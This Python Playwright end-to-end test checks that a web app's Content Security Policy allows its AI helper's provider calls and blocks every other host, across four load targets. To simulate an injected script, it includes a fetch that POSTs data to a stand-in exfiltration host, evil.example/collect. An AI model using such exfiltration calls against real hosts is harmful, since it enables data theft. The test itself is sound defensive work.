"""The content security policy (CONTRACTS-5 §1 a2; PLAN-v2 §6; R11 §3.2b): one CSP meta in src/app.html that allows what
Machi needs and nothing else. On four targets (index.html and the single file from disk, an http origin, the single file
as a sandboxed srcdoc preview, at phone size) with the helper off and on: the app boots and plays a few answers with no
policy violation and no page error; the helper reaches its provider (intercepted here); a request to any other host is
blocked by the policy (what an injected script would try). Writes out/ai-csp.json.
Run: timeout 1800 tools/with-browser.sh python3 tests/e2e/ai_csp.py"""
import asyncio, json, sys, threading, http.server, socketserver, functools, time
from playwright.async_api import async_playwright
from lib import OUT, ROOT, VIEWPORTS, save_json

FAILS, LOG = [], []
def check(cond, msg):
    LOG.append(("ok " if cond else "FAIL ") + msg)
    if not cond:
        FAILS.append(msg)

KEY = "sk-ant-api03-CSPTESTKEY-0123456789abcdefXYZ"
READY = "document.documentElement.getAttribute('data-ready') === '1'"
WATCH = "(() => { window.__csp = []; document.addEventListener('securitypolicyviolation', (e) => window.__csp.push(e.violatedDirective + ' ' + e.blockedURI)); })();"

class Quiet(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a):
        pass

# Playwright's wait_for_function evaluates its predicate with eval inside the page, which this policy forbids (no
# 'unsafe-eval': the app never needs it); evaluate() runs through the debugger protocol, so a poll with it is fine
async def wait_js(fr, expr, timeout=180):
    end = time.time() + timeout
    while time.time() < end:
        try:
            if await fr.evaluate("() => !!(" + expr + ")"):
                return True
        except Exception:
            pass
        await asyncio.sleep(0.25)
    raise TimeoutError(expr)

def serve():
    handler = functools.partial(Quiet, directory=str(ROOT))
    httpd = socketserver.ThreadingTCPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    return httpd, httpd.server_address[1]

async def provider(ctx, seen):
    async def handle(route):
        seen.append(route.request.url)
        body = { "content": [{ "type": "text", "text": json.dumps({ "ok": True }) }], "usage": { "input_tokens": 3, "output_tokens": 2 }, "model": "stand-in", "stop_reason": "end_turn" }
        await route.fulfill(status=200, headers={ "access-control-allow-origin": "*", "content-type": "application/json" }, body=json.dumps(body))
    await ctx.route("https://api.anthropic.com/**", handle)
    # a host the policy must block: the request never leaves (and if it did, this would answer)
    await ctx.route("https://evil.example/**", lambda r: (seen.append(r.request.url), asyncio.ensure_future(r.fulfill(status=200, headers={ "access-control-allow-origin": "*" }, body="leaked"))))

async def frame_of(page, srcdoc):
    if not srcdoc:
        return page
    await page.wait_for_selector("#f")
    for _ in range(200):
        fr = page.frames[1] if len(page.frames) > 1 else None
        if fr:
            return fr
        await page.wait_for_timeout(50)
    return page.main_frame

async def target(browser, name, url=None, srcdoc=False):
    ctx = await browser.new_context(viewport=VIEWPORTS["phone"], has_touch=True)
    await ctx.add_init_script(WATCH)
    seen = []
    await provider(ctx, seen)
    page = await ctx.new_page()
    page.set_default_timeout(120000)
    errors = []
    page.on("pageerror", lambda e: errors.append("pageerror: " + str(e)))
    page.on("console", lambda m: errors.append("console: " + m.text) if m.type == "error" else None)
    if srcdoc:
        html = (ROOT / "dist/machi.html").read_text(encoding="utf-8")
        await page.set_content("<iframe id=f sandbox='allow-scripts' style='border:0;width:100vw;height:100vh'></iframe>")
        await page.evaluate("h => { document.getElementById('f').srcdoc = h; }", html)
    else:
        await page.goto(url, timeout=180000)
    fr = await frame_of(page, srcdoc)
    await wait_js(fr, READY)
    has_meta = await fr.evaluate("() => !!document.querySelector('meta[http-equiv=\"Content-Security-Policy\"]')")
    check(has_meta, f"{name}: the policy is in the page")
    # helper off: a few answers of a session (the policy must not break play, audio or saving)
    await fr.evaluate("() => { if (M.app.chimera && M.app.chimera.closeLight) M.app.chimera.closeLight(); if (M.ui.dialog) M.ui.dialog.closeAll(); M.app.runner.start({ mode: 'free' }); }")
    played = 0
    for _ in range(40):
        st = await fr.evaluate("() => { const R = M.app.runner && M.app.runner._R(); return { scr: M.app.current(), phase: R ? R.phase : null }; }")
        if st["scr"] != "session":
            break
        clicked = await fr.evaluate("""() => { const q = (s) => document.querySelector(s);
          const b = q('[data-prac=continue]') || q('.fb .fb-next') || q('.trial .choice .opt') || q('.trial .opt') || q('[data-act=read-done]') || q('[data-act=repro-ok]') || q('.trial button.primary') || q('.trial button');
          if (b) { b.click(); return true; } return false; }""")
        played += 1 if clicked else 0
        await page.wait_for_timeout(120)
        if played >= 12:
            break
    check(played >= 5, f"{name}: helper off, a session plays ({played} taps)")
    v_off = await fr.evaluate("() => window.__csp.slice()")
    check(not v_off, f"{name}: no policy violation with the helper off ({v_off[:3]})")
    # helper on: the provider is reachable; any other host is blocked
    await fr.evaluate("k => { M.ai.turnOn('anthropic'); M.aiKeys.set('anthropic', k); }", KEY)
    r = await fr.evaluate("() => M.ai.test()")
    check(r.get("ok") is True, f"{name}: helper on, the provider answers ({r})")
    leak = await fr.evaluate("""() => fetch('https://evil.example/collect?x=1', { method: 'POST', body: 'k' }).then(() => 'sent', (e) => 'blocked: ' + e.name)""")
    await page.wait_for_timeout(200)
    v_on = await fr.evaluate("() => window.__csp.slice()")
    check(leak.startswith("blocked") and not any("evil.example" in u for u in seen), f"{name}: a request to another host is blocked ({leak})")
    check(any("connect-src" in v and "evil.example" in v for v in v_on), f"{name}: the policy names the blocked request ({v_on[:2]})")
    check(len([v for v in v_on if "evil.example" not in v]) == 0, f"{name}: nothing else was blocked ({v_on[:3]})")
    real = [e for e in errors if "evil.example" not in e and "Content Security Policy" not in e and "ERR_FAILED" not in e]
    check(not real, f"{name}: no page errors ({real[:3]})")
    await ctx.close()
    return { "target": name, "played": played, "violations_off": v_off, "violations_on": v_on }

async def main():
    httpd, port = serve()
    out = []
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch()
            try:
                out.append(await target(browser, "index.html from disk", url=(ROOT / "index.html").as_uri()))
                out.append(await target(browser, "single file from disk", url=(ROOT / "dist/machi.html").as_uri()))
                out.append(await target(browser, "http origin", url=f"http://127.0.0.1:{port}/index.html"))
                out.append(await target(browser, "sandboxed srcdoc preview", srcdoc=True))
            finally:
                await browser.close()
    finally:
        httpd.shutdown()
    save_json("ai-csp.json", { "log": LOG, "targets": out })
    print("\n".join(LOG))
    print(f"{len(LOG) - len(FAILS)} ok, {len(FAILS)} failed")
    sys.exit(1 if FAILS else 0)

asyncio.run(main())
